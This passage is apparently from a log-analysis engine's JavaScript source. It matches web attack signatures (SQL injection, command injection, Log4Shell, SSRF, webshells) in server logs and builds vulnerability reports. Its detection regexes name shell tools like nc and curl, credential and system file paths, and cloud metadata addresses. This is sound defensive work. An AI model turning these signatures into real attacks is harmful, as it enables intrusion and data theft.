/* LogSentinel - 本地日志分析与渗透测试报告生成引擎 */
(function () {
  'use strict';

  const SEV = {
    critical: { label: '严重', color: '#dc2626', weight: 26 },
    high: { label: '高危', color: '#ea580c', weight: 16 },
    medium: { label: '中危', color: '#d97706', weight: 9 },
    low: { label: '低危', color: '#2f6fed', weight: 4 },
    info: { label: '信息', color: '#94a3b8', weight: 1 }
  };
  const SEV_ORDER = ['critical', 'high', 'medium', 'low', 'info'];

  const RULES = [
    { id: 'sqli-union', name: 'SQL 注入（联合查询）', type: 'SQL注入', scene: 'Web 参数 / API 查询参数', sev: 'high', target: 'url', re: 'union\\s+(all\\s+)?select', owasp: 'A03:2021 注入', cwe: 'CWE-89', desc: '在请求参数中检测到 UNION SELECT 结构，疑似尝试联合查询窃取数据库数据。', impact: '攻击者可读取数据库任意表数据，包括管理员账号与密码哈希，进而脱库或获取系统权限。', fix: '使用参数化查询或预编译语句，对输入做严格类型与白名单校验，最小化数据库账户权限。' },
    { id: 'sqli-bool', name: 'SQL 注入（布尔盲注）', type: 'SQL注入', scene: '登录 / 查询功能', sev: 'high', target: 'url', re: '(?:%27|\\\')\\s*(?:or|and)\\s+[\\d\\\'"%]+\\s*=\\s*[\\d\\\'"%]+', owasp: 'A03:2021 注入', cwe: 'CWE-89', desc: '参数中出现恒真/恒假逻辑拼接，符合布尔盲注特征。', impact: '可在无回显情况下逐字符推断数据库内容，造成敏感数据泄露。', fix: '统一使用绑定变量，禁止字符串拼接 SQL；开启 WAF 注入规则并记录告警。' },
    { id: 'sqli-time', name: 'SQL 注入（时间盲注）', type: 'SQL注入', scene: '查询 / 搜索接口', sev: 'high', target: 'url', re: 'sleep\\s*\\(|benchmark\\s*\\(|waitfor\\s+delay|pg_sleep\\s*\\(', owasp: 'A03:2021 注入', cwe: 'CWE-89', desc: '检测到数据库延时函数，疑似时间盲注探测。', impact: '攻击者通过响应时间推断数据，可造成数据库资源耗尽与数据泄露。', fix: '参数化查询；限制数据库函数白名单；对异常耗时请求设置超时与熔断。' },
    { id: 'sqli-error', name: 'SQL 注入（报错注入）', type: 'SQL注入', scene: 'Web 参数', sev: 'high', target: 'url', re: 'information_schema|extractvalue\\s*\\(|updatexml\\s*\\(|exp\\s*\\(\\s*~', owasp: 'A03:2021 注入', cwe: 'CWE-89', desc: '请求中包含数据库元数据或报错注入函数。', impact: '通过错误信息回显获取数据库结构、表名与字段内容。', fix: '关闭生产环境详细错误回显，统一错误页面；使用预编译语句。' },
    { id: 'sqli-tool', name: '自动化 SQL 注入工具扫描', type: 'SQL注入', scene: '全站请求', sev: 'medium', target: 'all', re: 'sqlmap|havij|sqlninja|bsqlbf', owasp: 'A03:2021 注入', cwe: 'CWE-89', desc: '发现已知 SQL 注入自动化工具特征。', impact: '表明系统正被自动化工具针对性探测，存在被批量利用的风险。', fix: '封禁来源 IP，加强 WAF 规则，及时修复可被探测的注入点。' },
    { id: 'xss-script', name: '反射型 XSS 尝试', type: 'XSS', scene: '搜索 / 评论区 / URL 参数', sev: 'medium', target: 'url', re: '<\\s*script|%3c\\s*script|<\\s*/\\s*script', owasp: 'A03:2021 注入', cwe: 'CWE-79', desc: '参数中出现 script 标签，疑似跨站脚本注入测试。', impact: '可在用户浏览器中执行恶意脚本，盗取会话凭证或发起钓鱼。', fix: '输出编码（HTML/JS/URL 上下文区分），启用 CSP，设置 Cookie HttpOnly。' },
    { id: 'xss-event', name: '事件型 XSS 尝试', type: 'XSS', scene: '表单 / URL 参数', sev: 'medium', target: 'url', re: 'on(?:error|load|click|mouseover|focus)\\s*=|javascript\\s*:|alert\\s*\\(', owasp: 'A03:2021 注入', cwe: 'CWE-79', desc: '检测到事件处理器或 javascript 伪协议载荷。', impact: '绕过简单过滤后在受害者浏览器执行脚本，危害用户会话安全。', fix: '对用户输入进行实体编码与白名单过滤，避免将其插入 HTML 属性上下文。' },
    { id: 'rce-cmd', name: '操作系统命令注入', type: '命令注入', scene: 'ping / 导出 / 文件处理接口', sev: 'critical', target: 'all', re: ';\\s*(?:cat|whoami|id|uname|ls|curl|wget|bash|sh|nc|python)\\b|\\|\\s*(?:whoami|id|cat|bash|sh)\\b|`\\s*(?:whoami|id|cat)\\s*`', owasp: 'A03:2021 注入', cwe: 'CWE-78', desc: '请求中出现命令分隔符与系统命令组合，符合命令注入特征。', impact: '攻击者可在服务器执行任意系统命令，读写文件、反弹 Shell，最终控制主机。', fix: '避免调用系统命令；必须调用时使用参数数组与安全 API，严禁拼接用户输入。' },
    { id: 'rce-log4j', name: 'Log4Shell / 表达式注入', type: '框架或组件通用型漏洞', scene: 'HTTP Header / 参数', sev: 'critical', target: 'all', re: '\\$\\{jndi:|\\$\\{env:|java\\.lang\\.Runtime|getRuntime\\s*\\(', owasp: 'A06:2021 易受攻击组件', cwe: 'CWE-917', desc: '检测到 JNDI 查找或 Java 运行时调用载荷，疑似 Log4Shell 类漏洞利用。', impact: '可远程加载恶意类执行任意代码，直接获取服务器权限。', fix: '立即升级 Log4j2 / 相关组件至修复版本，禁用 JNDI 查找，出网限制。' },
    { id: 'rce-template', name: '服务端模板注入', type: '代码注入', scene: '模板渲染 / 通知接口', sev: 'high', target: 'all', re: '\\$\\{#|%\\{#|#\\{.*?\\}|\\{%.*?%\\}|__import__\\s*\\(', owasp: 'A03:2021 注入', cwe: 'CWE-1336', desc: '检测到模板表达式语法载荷，疑似 SSTI 测试。', impact: '可执行服务端模板表达式，进一步导致任意代码执行。', fix: '使用固定模板，禁止用户控制模板内容；升级模板引擎并限制可执行对象。' },
    { id: 'traversal', name: '任意文件读取 / 目录遍历', type: '任意文件读取', scene: '下载 / 静态资源 / 文件接口', sev: 'high', target: 'url', re: '(?:\\.\\./|\\.\\.\\\\|%2e%2e|%252e%252e)|/etc/passwd|win\\.ini|boot\\.ini|/proc/self/environ', owasp: 'A01:2021 失效的访问控制', cwe: 'CWE-22', desc: '请求路径中包含目录跳转序列或系统敏感文件路径。', impact: '可读取配置文件、源码与凭据，为后续渗透提供关键信息。', fix: '规范化路径并校验根目录边界，使用文件 ID 映射代替直接路径传参。' },
    { id: 'lfi-rfi', name: '文件包含（LFI/RFI）', type: '文件包含(RFI/LFI)', scene: 'include / page / template 参数', sev: 'high', target: 'url', re: '(?:include|require|file|page|path|template)\\s*=\\s*(?:https?://|php://|data:|file://|phar://)', owasp: 'A03:2021 注入', cwe: 'CWE-98', desc: '文件类参数被传入远程或伪协议地址。', impact: '可包含恶意脚本或读取本地文件，导致代码执行与信息泄露。', fix: '使用白名单文件名映射，禁用 allow_url_include，限制可访问目录。' },
    { id: 'ssrf', name: '服务端请求伪造（SSRF）', type: 'SSRF', scene: 'URL 预览 / 图片抓取 / 回调接口', sev: 'high', target: 'url', re: '(?:url|uri|target|callback|image|webhook|fetch|host)\\s*=\\s*(?:https?://|gopher://|dict://|file://)?(?:127\\.|localhost|169\\.254|10\\.|192\\.168|172\\.(?:1[6-9]|2\\d|3[01]))', owasp: 'A10:2021 服务端请求伪造', cwe: 'CWE-918', desc: '服务端请求参数指向内网或云元数据地址。', impact: '可探测内网服务、读取云主机临时凭据，威胁内网安全。', fix: '目标地址白名单化，解析后校验 IP，禁止内网段与元数据地址，限制协议。' },
    { id: 'ssrf-meta', name: '云元数据 / 非 HTTP 协议探测', type: 'SSRF', scene: '回调 / 图片 / 导入接口', sev: 'high', target: 'all', re: 'gopher://|dict://|169\\.254\\.169\\.254|metadata\\.google\\.internal|metadata\\.tencentcloudapi\\.com|interactsh|\\.oastify\\.com|burpcollaborator', owasp: 'A10:2021 服务端请求伪造', cwe: 'CWE-918', desc: '检测到云元数据地址或 gopher/dict 协议载荷。', impact: '可获取云控制台临时密钥，造成云资源被接管。', fix: '强制 IMDSv2，阻断 169.254.169.254 出网，限制请求协议为 HTTP(S)。' },
    { id: 'xxe', name: 'XML 外部实体注入（XXE）', type: 'XXE', scene: 'XML 上传 / SOAP 接口', sev: 'medium', target: 'all', re: '<!doctype|<!entity|\\bsystem\\s+["\\\']file:|xinclude', owasp: 'A05:2021 安全配置错误', cwe: 'CWE-611', desc: 'XML 内容包含 DOCTYPE / ENTITY 声明。', impact: '可读取服务器任意文件、探测内网端口，甚至执行系统命令。', fix: '禁用 DTD 与外部实体解析，使用安全的 XML 解析器配置。' },
    { id: 'upload-shell', name: 'WebShell 文件上传', type: '文件上传', scene: '头像 / 附件 / 图片上传', sev: 'critical', target: 'all', re: 'filename\\s*=\\s*["\\\'][^"\\\']*\\.(?:php|jsp|jspx|asp|aspx|phtml|phar)["\\\']|<\\?php|@eval\\s*\\(|antsword|behinder', owasp: 'A04:2021 不安全设计', cwe: 'CWE-434', desc: '上传文件名或内容中出现可执行脚本特征。', impact: '成功上传后可直接获得 WebShell，进而控制整个服务器。', fix: '限制扩展名白名单、校验文件头与内容，重命名存储并禁止上传目录执行脚本。' },
    { id: 'webshell-access', name: 'WebShell 访问行为', type: '文件上传', scene: 'Web 目录访问', sev: 'critical', target: 'url', re: '/(?:shell|cmd|eval|antsword|behinder|muma)\\.(?:php|jsp|aspx|phtml)', owasp: 'A04:2021 不安全设计', cwe: 'CWE-434', desc: '请求路径疑似已落地的 WebShell 文件。', impact: '表明攻击者可能已取得服务器端代码执行能力。', fix: '立即排查对应文件与进程，隔离主机，检查上传链路与权限配置。' },
    { id: 'brute-force', name: '暴力破解 / 撞库', type: '弱口令', scene: '登录 / SSH / 后台', sev: 'medium', target: 'msg', re: 'failed password|authentication failure|invalid user|login failed|failed login|bad password|authentication failed|密码错误', aggregate: 'ip', threshold: 5, owasp: 'A07:2021 身份识别与认证失效', cwe: 'CWE-307', desc: '同一来源在短时间内出现大量认证失败记录。', impact: '攻击者可猜解账号口令，获取后台或主机访问权限。', fix: '启用登录失败锁定与验证码，使用强密码策略与多因素认证。' },
    { id: 'weak-cred', name: '弱口令尝试', type: '弱口令', scene: '登录 / 表单提交', sev: 'medium', target: 'all', re: '(?:password|passwd|pwd)\\s*=\\s*(?:123456|admin|password|111111|qwerty|root|test)|admin[:=]admin|root[:=]root', owasp: 'A07:2021 身份识别与认证失效', cwe: 'CWE-521', desc: '登录载荷中使用常见弱口令。', impact: '弱口令易被爆破或撞库利用，导致未授权访问。', fix: '强制复杂度策略，禁用默认口令，接入密码泄露库检测。' },
    { id: 'sensitive-path', name: '敏感文件 / 目录探测', type: '敏感信息泄漏', scene: 'Web 根目录 / 管理接口', sev: 'medium', target: 'url', re: '/\\.git(?:/|\\b)|/\\.env\\b|/\\.svn/|/backup/|/dump\\.sql|/phpmyadmin|/actuator/(?:env|heapdump)|/swagger-ui|/WEB-INF/|/\\.aws/|/wp-config\\.php|/\\.DS_Store', owasp: 'A05:2021 安全配置错误', cwe: 'CWE-200', desc: '请求指向版本控制文件、备份或调试接口等敏感路径。', impact: '可能泄露源码、数据库凭据、环境变量与内部架构信息。', fix: '删除敏感文件，关闭生产环境调试端点，配置访问控制与目录禁止列表。' },
    { id: 'unauth-admin', name: '管理后台 / 调试端点访问', type: '权限越权', scene: '后台 / 运维接口', sev: 'low', target: 'url', re: '/(?:admin|manage|console|actuator|druid|swagger)(?:/|\\b)', owasp: 'A01:2021 失效的访问控制', cwe: 'CWE-862', desc: '检测到对管理或调试端点的直接访问，需结合鉴权结果人工确认。', impact: '若鉴权缺失，攻击者可直接进入管理后台操作全部数据。', fix: '所有管理接口强制鉴权与最小权限，调试端点仅内网开放或关闭。' },
    { id: 'idor-enum', name: '参数遍历 / 越权数据访问', type: '权限越权', scene: '详情查询 / 订单 / 用户信息', sev: 'medium', target: 'url', re: '(?:id|uid|user_id|order_id|policy_no|no)\\s*=\\s*\\d+', aggregate: 'param', threshold: 2, owasp: 'A01:2021 失效的访问控制', cwe: 'CWE-639', desc: '同一来源连续遍历有规律的对象编号，疑似越权数据探测。', impact: '可批量获取他人订单、个人信息等敏感数据。', fix: '每次数据访问校验当前用户与该资源的归属关系，使用不可预测 ID。' },
    { id: 'framework', name: '已知框架 / 组件漏洞利用', type: '框架或组件通用型漏洞', scene: '中间件 / 开发框架', sev: 'high', target: 'all', re: '/struts2/|/invoke\\.action|class\\.module\\.classloader|spring4shell|/shiro/|/solr/|/jenkins/script', owasp: 'A06:2021 易受攻击组件', cwe: 'CWE-1104', desc: '请求指向已知高危组件漏洞的常见利用路径。', impact: '通用组件漏洞通常可直接导致远程代码执行或敏感信息泄露。', fix: '梳理组件资产清单，升级至官方修复版本，关闭不必要的管理端点。' },
    { id: 'scanner', name: '自动化扫描器探测', type: '运维不当', scene: '全站请求', sev: 'low', target: 'ua', re: 'sqlmap|nikto|acunetix|nessus|nmap|masscan|wpscan|dirbuster|gobuster|fuzz Faster|xxscan', owasp: 'A05:2021 安全配置错误', cwe: 'CWE-200', desc: 'User-Agent 命中常见安全扫描工具。', impact: '表明系统已被自动化情报收集，后续可能伴随针对性攻击。', fix: '对扫描行为限速与封禁，收敛对外暴露面，完善日志监控告警。' },
    { id: 'dnslog', name: 'DNSLog / 带外探测', type: 'SSRF', scene: '任意带外交互点', sev: 'medium', target: 'all', re: 'ceye\\.io|dnslog\\.cn|burpcollaborator|interactsh|\\.oastify\\.com', owasp: 'A10:2021 服务端请求伪造', cwe: 'CWE-918', desc: '请求中包含带外探测域名，常用于验证无回显漏洞。', impact: '说明攻击者正在验证盲注、SSRF 或命令执行漏洞是否可达。', fix: '限制服务器主动外联域名与端口，审计出站 DNS 请求。' },
    { id: 'info-leak', name: '组件版本信息暴露', type: '敏感信息泄漏', scene: 'HTTP 响应头 / 错误页', sev: 'low', target: 'all', re: 'X-Powered-By:\\s*(?:ASP\\.NET|PHP|Express)|Server:\\s*(?:Apache|nginx|IIS)/[\\d.]+|PHP/[\\d.]+', owasp: 'A05:2021 安全配置错误', cwe: 'CWE-200', desc: '响应中包含组件版本信息。', impact: '便于攻击者匹配已知漏洞，提升攻击成功率。', fix: '隐藏或统一响应头中的版本信息，及时修补组件漏洞。' }
  ];

  const CHECKLIST = [
    ['越权逻辑类', '登录功能', '登录处提示信息不合理，如：密码不正确'],
    ['越权逻辑类', '登录功能', '登录是否成功使用前端校验', null, false],
    ['越权逻辑类', '登录功能', '登录密码编码在 js 文件中', null, false],
    ['越权逻辑类', '登录功能', '分开校验验证码与用户名密码', null, false],
    ['越权逻辑类', '登录功能', '退出系统后 session 未失效', null, false],
    ['越权逻辑类', '登录功能', '无图形验证码或图形验证码存在问题', 'brute-force'],
    ['越权逻辑类', '登录功能', '短信验证码 / 邮箱消息相关', null, false],
    ['越权逻辑类', '注册功能', '提示信息不合理，如：用户已存在', null, false],
    ['越权逻辑类', '注册功能', '注册缺少人机校验导致批量注册', 'brute-force'],
    ['越权逻辑类', '找回 / 重置密码', '存在步骤在前端校验', null, false],
    ['越权逻辑类', '找回 / 重置密码', '通过单一元素即可修改密码', null, false],
    ['越权逻辑类', '找回 / 重置密码', '数据接口未做严格权限检查', null, false],
    ['越权逻辑类', '数据查询 / 增删改', '未授权能够操作增删改查接口', 'unauth-admin'],
    ['越权逻辑类', '数据查询 / 增删改', '未校验平行 / 垂直权限，遍历有规律的 id', 'idor-enum'],
    ['越权逻辑类', '关键查询 / 下载', '无验证码导致批量提交', 'idor-enum'],
    ['越权逻辑类', '关键查询 / 下载', '下载地址包含明文保单号或有规律的值', 'idor-enum'],
    ['越权逻辑类', '个人信息功能', '未脱敏显示敏感信息或显示不必要信息', 'sensitive-path'],
    ['越权逻辑类', '管理后台', '管理 / 调试端点可直接访问', 'unauth-admin'],
    ['注入类', '查询 / 搜索参数', 'SQL 注入（可显 / 报错 / 盲注）', ['sqli-union', 'sqli-bool', 'sqli-time', 'sqli-error']],
    ['注入类', '全站请求', '自动化 SQL 注入工具探测', 'sqli-tool'],
    ['注入类', '搜索 / 评论 / URL 参数', 'XSS 跨站脚本', ['xss-script', 'xss-event']],
    ['注入类', 'ping / 导出 / 文件处理', '操作系统命令注入', 'rce-cmd'],
    ['注入类', 'HTTP Header / 参数', 'Log4Shell / 表达式注入', 'rce-log4j'],
    ['注入类', '模板渲染 / 通知接口', '服务端模板注入', 'rce-template'],
    ['注入类', 'XML 上传 / SOAP', 'XXE 外部实体注入', 'xxe'],
    ['注入类', '代码执行功能点', '代码注入', 'rce-template'],
    ['文件操作类', '下载 / 静态资源', '任意文件读取 / 目录遍历', 'traversal'],
    ['文件操作类', 'include / page 参数', '文件包含 LFI / RFI', 'lfi-rfi'],
    ['文件操作类', '头像 / 附件上传', '文件上传获取 WebShell', 'upload-shell'],
    ['文件操作类', 'Web 目录', 'WebShell 访问行为', 'webshell-access'],
    ['服务端请求类', 'URL 预览 / 图片抓取', 'SSRF 访问内网服务', 'ssrf'],
    ['服务端请求类', '回调 / 导入接口', '云元数据 / 非 HTTP 协议探测', 'ssrf-meta'],
    ['服务端请求类', '带外交互点', 'DNSLog / OOB 探测', 'dnslog'],
    ['敏感信息类', 'Web 根目录', '版本控制 / 备份 / 配置文件泄露', 'sensitive-path'],
    ['敏感信息类', 'HTTP 响应头', '组件版本信息暴露', 'info-leak'],
    ['敏感信息类', '错误页面', '详细报错信息泄露', 'sqli-error'],
    ['认证与会话类', '登录接口', '暴力破解 / 撞库', 'brute-force'],
    ['认证与会话类', '登录接口', '弱口令', 'weak-cred'],
    ['认证与会话类', '会话管理', '会话固定 / 注销未失效', null, false],
    ['认证与会话类', 'Cookie', 'Cookie 缺少 HttpOnly / Secure 属性', null, false],
    ['组件与框架类', '中间件 / 框架', '已知通用组件漏洞利用', 'framework'],
    ['组件与框架类', 'Web 服务', '敏感目录 / 调试端点暴露', 'sensitive-path'],
    ['组件与框架类', '全站请求', '自动化扫描器探测', 'scanner'],
    ['业务逻辑类', '订单 / 支付 / 优惠券', '业务逻辑缺陷（刷单 / 刷券）', null, false],
    ['业务逻辑类', '短信 / 邮件接口', '短信轰炸 / 邮件滥用', null, false],
    ['业务逻辑类', '数据接口', 'CSRF 跨站请求伪造', null, false],
    ['业务逻辑类', '文件下载', '下载地址可预测导致批量拉取', 'idor-enum'],
    ['运维安全类', '服务器配置', '运维信息 / 配置文件泄露', 'sensitive-path'],
    ['运维安全类', '出站流量', '服务器异常外联', 'dnslog']
  ];

  const LOG_TYPES = ['auto', 'access', 'json', 'csv', 'syslog', 'auth', 'waf', 'keyvalue', 'text'];

  const state = {
    files: [], events: [], hits: [], vulns: [], checklist: [], reportHTML: '',
    aiText: '', llm: { url: '', key: '', model: '' }, analyzing: false
  };

  const $ = (id) => document.getElementById(id);
  const esc = (s) => String(s == null ? '' : s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
  const fmt = (n) => Number(n || 0).toLocaleString('zh-CN');
  const safeDecode = (s) => {
    let out = String(s || '');
    for (let i = 0; i < 2; i++) {
      try { const d = decodeURIComponent(out.replace(/\+/g, ' ')); if (d === out) break; out = d; } catch (e) { break; }
    }
    return out;
  };
  const toast = (msg, kind) => {
    const el = document.createElement('div');
    el.className = 'toast ' + (kind || '');
    el.textContent = msg;
    $('toastHost').appendChild(el);
    setTimeout(() => { el.style.opacity = '0'; el.style.transition = 'opacity .3s'; setTimeout(() => el.remove(), 300); }, 3200);
  };
  const download = (name, content, type) => {
    const blob = new Blob(['\ufeff', content], { type: type || 'text/plain;charset=utf-8' });
    const a = document.createElement('a');
    a.href = URL.createObjectURL(blob); a.download = name;
    document.body.appendChild(a); a.click(); a.remove();
    setTimeout(() => URL.revokeObjectURL(a.href), 1000);
  };

  /* ---------- 日志解析 ---------- */
  function csvSplit(line, sep) {
    const out = []; let cur = '', quoted = false;
    for (let i = 0; i < line.length; i++) {
      const c = line[i];
      if (c === '"') { if (quoted && line[i + 1] === '"') { cur += '"'; i++; } else quoted = !quoted; }
      else if (c === sep && !quoted) { out.push(cur.trim()); cur = ''; }
      else cur += c;
    }
    out.push(cur.trim()); return out;
  }
  const pick = (o, names) => {
    for (const n of names) {
      const k = Object.keys(o).find((x) => x.toLowerCase().replace(/[-_]/g, '') === n.toLowerCase().replace(/[-_]/g, ''));
      if (k && o[k] !== undefined && o[k] !== null && o[k] !== '') return o[k];
    }
    return '';
  };
  function normalize(ev) {
    const url = String(ev.url || '');
    const qIdx = url.indexOf('?');
    ev.path = ev.path || (qIdx >= 0 ? url.slice(0, qIdx) : url);
    ev.query = ev.query || (qIdx >= 0 ? url.slice(qIdx + 1) : '');
    ev.status = ev.status || '';
    ev.line = ev.line || 0;
    ev.raw = String(ev.raw || [ev.ts, ev.ip, ev.method, ev.url, ev.status, ev.message].filter(Boolean).join(' '));
    return ev;
  }
  function parseAccessLine(line, source, idx) {
    const m = line.match(/^(\S+)\s+\S+\s+\S+\s+\[([^\]]+)\]\s+"([^"]*)"\s+(\d{3})\s+(\S+)\s+"([^"]*)"\s+"([^"]*)"/)
      || line.match(/^(\S+)\s+\S+\s+\S+\s+\[([^\]]+)\]\s+"([^"]*)"\s+(\d{3})/);
    if (!m) return null;
    const req = (m[3] || '').split(/\s+/);
    return normalize({ source, line: idx, ts: m[2], ip: m[1], method: req[0] || '', url: req[1] || '', status: m[4], ua: m[7] || (m[6] || ''), raw: line });
  }
  function parseJsonLine(line, source, idx) {
    let o;
    try { o = JSON.parse(line); } catch (e) { return null; }
    if (Array.isArray(o)) o = o[0];
    if (!o || typeof o !== 'object') return null;
    const url = String(pick(o, ['url', 'uri', 'path', 'request', 'requesturi', 'fullurl', 'target']) || '');
    const message = String(pick(o, ['message', 'msg', 'eventmessage', 'alert', 'signature', 'sig', 'rule', 'description', 'detail']) || '');
    return normalize({
      source, line: idx,
      ts: pick(o, ['timestamp', 'time', '@timestamp', 'date', 'ts', 'datetime']),
      ip: pick(o, ['ip', 'srcip', 'sourceip', 'clientip', 'remoteaddr', 'src', 'client_ip', 'host']),
      method: pick(o, ['method', 'httpmethod', 'verb']),
      url, status: pick(o, ['status', 'statuscode', 'code', 'response']),
      ua: pick(o, ['ua', 'useragent', 'user_agent']),
      body: pick(o, ['body', 'payload', 'query', 'params', 'data', 'postdata']),
      message, raw: line
    });
  }
  function parseCsv(lines, source) {
    if (!lines.length) return [];
    const sep = (lines[0].match(/\t/g) || []).length > (lines[0].match(/,/g) || []).length ? '\t' : ',';
    const head = csvSplit(lines[0], sep).map((h) => h.replace(/^\ufeff/, ''));
    const out = [];
    lines.slice(1).forEach((line, i) => {
      if (!line.trim()) return;
      const cells = csvSplit(line, sep);
      const o = {}; head.forEach((h, j) => { o[h] = cells[j] || ''; });
      const url = String(pick(o, ['url', 'uri', 'path', 'request', 'target', 'payload']) || '');
      const message = String(pick(o, ['message', 'msg', 'signature', 'sig', 'rule', 'alert', 'event', 'description']) || '');
      out.push(normalize({
        source, line: i + 2,
        ts: pick(o, ['timestamp', 'time', 'date', 'ts']),
        ip: pick(o, ['ip', 'srcip', 'sourceip', 'clientip', 'src', 'source_ip']),
        method: pick(o, ['method', 'verb']), url,
        status: pick(o, ['status', 'code', 'response']),
        ua: pick(o, ['ua', 'useragent']),
        body: pick(o, ['payload', 'body', 'data', 'query']),
        message, raw: line
      }));
    });
    return out;
  }
  function parseSyslogLine(line, source, idx) {
    const m = line.match(/^(?:<\d+>)?([A-Z][a-z]{2}\s+\d+\s+\d{2}:\d{2}:\d{2})\s+([\w.-]+)\s+([^:]+):\s*(.*)$/);
    if (!m) return null;
    const ipInMsg = (m[4].match(/\b\d{1,3}(?:\.\d{1,3}){3}\b/) || [])[0] || m[2];
    return normalize({ source, line: idx, ts: m[1], ip: ipInMsg, message: m[4], raw: line });
  }
  function parseAuthLine(line, source, idx) {
    if (!/failed password|invalid user|accepted password|authentication failure|session opened/i.test(line)) return null;
    const ip = (line.match(/from\s+(\d+\.\d+\.\d+\.\d+)/) || [])[1] || '';
    const user = (line.match(/for\s+(?:invalid user\s+)?(\S+)\s+from/) || [])[1] || '';
    return normalize({ source, line: idx, ts: (line.match(/^[A-Z][a-z]{2}\s+\d+\s+\d{2}:\d{2}:\d{2}/) || [])[0] || '', ip, message: line, raw: line });
  }
  function parseKeyVal(line, source, idx) {
    const pairs = {};
    line.split(/\s+(?=[\w.@-]+=)/).forEach((p) => { const i = p.indexOf('='); if (i > 0) pairs[p.slice(0, i)] = p.slice(i + 1).replace(/^["']|["']$/g, ''); });
    if (!Object.keys(pairs).length) return null;
    return normalize({
      source, line: idx, ts: pick(pairs, ['timestamp', 'time', 'ts']),
      ip: pick(pairs, ['src', 'srcip', 'sourceip', 'clientip', 'ip']),
      method: pick(pairs, ['method']), url: pick(pairs, ['url', 'uri', 'path', 'request']),
      status: pick(pairs, ['status', 'code']), ua: pick(pairs, ['ua']),
      message: pick(pairs, ['msg', 'message', 'sig', 'signature', 'alert', 'rule']),
      body: pick(pairs, ['payload', 'data']), raw: line
    });
  }
  function detectType(lines) {
    const sample = lines.slice(0, 40);
    let score = { access: 0, json: 0, csv: 0, syslog: 0, auth: 0, keyvalue: 0 };
    sample.forEach((l) => {
      if (!l.trim()) return;
      if (parseAccessLine(l, '', 0)) score.access++;
      if (/^\s*[\[{]/.test(l)) { try { JSON.parse(l); score.json++; } catch (e) {} }
      if (parseSyslogLine(l, '', 0)) score.syslog++;
      if (/failed password|invalid user|authentication failure/i.test(l)) score.auth++;
      if (/\b\w+=["']?\S+/.test(l)) score.keyvalue++;
    });
    if (sample.length > 2 && csvSplit(sample[0], ',').length >= 3) {
      const n = csvSplit(sample[0], ',').length;
      if (sample.slice(1, 6).filter((l) => csvSplit(l, ',').length === n).length >= 3) score.csv += 6;
    }
    const best = Object.keys(score).sort((a, b) => score[b] - score[a])[0];
    return score[best] > 0 ? best : 'text';
  }
  function parseContent(name, content, forced) {
    const lines = String(content).split(/\r?\n/).filter((l, i) => l.trim() || i === 0);
    const type = forced && forced !== 'auto' ? forced : detectType(lines);
    let events = [];
    if (type === 'access') events = lines.map((l, i) => parseAccessLine(l, name, i + 1)).filter(Boolean);
    else if (type === 'json') {
      events = lines.map((l, i) => parseJsonLine(l, name, i + 1)).filter(Boolean);
      if (!events.length && lines.length) {
        try {
          const arr = JSON.parse(lines.join('\n'));
          const list = Array.isArray(arr) ? arr : (arr.logs || arr.events || arr.data || [arr]);
          events = list.map((o, i) => parseJsonLine(JSON.stringify(o), name, i + 1)).filter(Boolean);
        } catch (e) {}
      }
    }
    else if (type === 'csv') events = parseCsv(lines, name);
    else if (type === 'syslog') events = lines.map((l, i) => parseAuthLine(l, name, i + 1) || parseSyslogLine(l, name, i + 1) || normalize({ source: name, line: i + 1, message: l, raw: l })).filter(Boolean);
    else if (type === 'auth') events = lines.map((l, i) => parseAuthLine(l, name, i + 1) || normalize({ source: name, line: i + 1, message: l, raw: l })).filter(Boolean);
    else if (type === 'keyvalue') events = lines.map((l, i) => parseKeyVal(l, name, i + 1) || normalize({ source: name, line: i + 1, message: l, raw: l })).filter(Boolean);
    else events = lines.map((l, i) => normalize({ source: name, line: i + 1, message: l, raw: l })).filter(Boolean);
    return { type, events };
  }

  /* ---------- 检测 ---------- */
  const ruleCache = {};
  function regexOf(rule) {
    if (!ruleCache[rule.id]) ruleCache[rule.id] = new RegExp(rule.re, 'i');
    ruleCache[rule.id].lastIndex = 0;
    return ruleCache[rule.id];
  }
  function haystack(ev, target) {
    const url = safeDecode(ev.path + ' ' + ev.query + ' ' + (ev.body || ''));
    const msg = safeDecode(ev.message || '');
    if (target === 'url') return url + ' ' + (ev.raw || '');
    if (target === 'msg') return msg + ' ' + (ev.raw || '');
    if (target === 'ua') return (ev.ua || '') + ' ' + (ev.raw || '');
    return [url, msg, ev.ua || '', ev.raw || ''].join(' ');
  }
  function makeHit(rule, ev, extra) {
    return Object.assign({ ruleId: rule.id, ruleName: rule.name, type: rule.type, sev: rule.sev,
      ip: ev.ip || '-', ts: ev.ts || '-', source: ev.source, line: ev.line, evidence: ev.raw || '', status: 'present' }, extra || {});
  }
  function analyze() {
    state.hits = [];
    const simple = RULES.filter((r) => !r.aggregate);
    state.events.forEach((ev) => {
      simple.forEach((rule) => {
        const text = haystack(ev, rule.target);
        const re = regexOf(rule);
        if (re.test(text)) state.hits.push(makeHit(rule, ev));
      });
    });
    // 聚合规则：暴力破解、参数遍历
    RULES.filter((r) => r.aggregate).forEach((rule) => {
      const groups = {};
      state.events.forEach((ev) => {
        const text = haystack(ev, rule.target);
        if (!regexOf(rule).test(text)) return;
        const key = ev.ip || 'unknown';
        const g = (groups[key] = groups[key] || { events: [], values: new Set() });
        if (g.events.length < 50) g.events.push(ev);
        if (rule.aggregate === 'param') {
          const m = text.match(/(?:id|uid|user_id|order_id|policy_no|no)\s*=\s*(\d+)/i);
          if (m) g.values.add(m[1]);
        }
      });
      Object.keys(groups).forEach((key) => {
        const g = groups[key];
        const enough = rule.aggregate === 'param' ? g.values.size >= (rule.threshold || 2) : g.events.length >= (rule.threshold || 5);
        if (!enough) return;
        const ev = g.events[0];
        state.hits.push(makeHit(rule, ev, {
          ip: ev.ip || key,
          count: rule.aggregate === 'param' ? g.values.size : g.events.length,
          evidence: g.events.slice(0, 4).map((e) => e.raw).join('\n'),
          firstTs: g.events[0].ts, lastTs: g.events[g.events.length - 1].ts
        }));
      });
    });
    buildVulns();
    buildChecklist();
    state.aiText = localInsight();
    renderAll();
  }
  function buildVulns() {
    const map = {};
    state.hits.forEach((h) => { (map[h.ruleId] = map[h.ruleId] || []).push(h); });
    state.vulns = Object.keys(map).map((id, i) => {
      const rule = RULES.find((r) => r.id === id);
      const hits = map[id];
      const ips = [...new Set(hits.map((h) => h.ip))];
      const evidence = hits.slice(0, 6).map((h) => h.evidence);
      const urls = [...new Set(hits.map((h) => (h.source || '') + ':' + h.line))].slice(0, 8);
      return {
        no: 'VUL-' + String(i + 1).padStart(3, '0'),
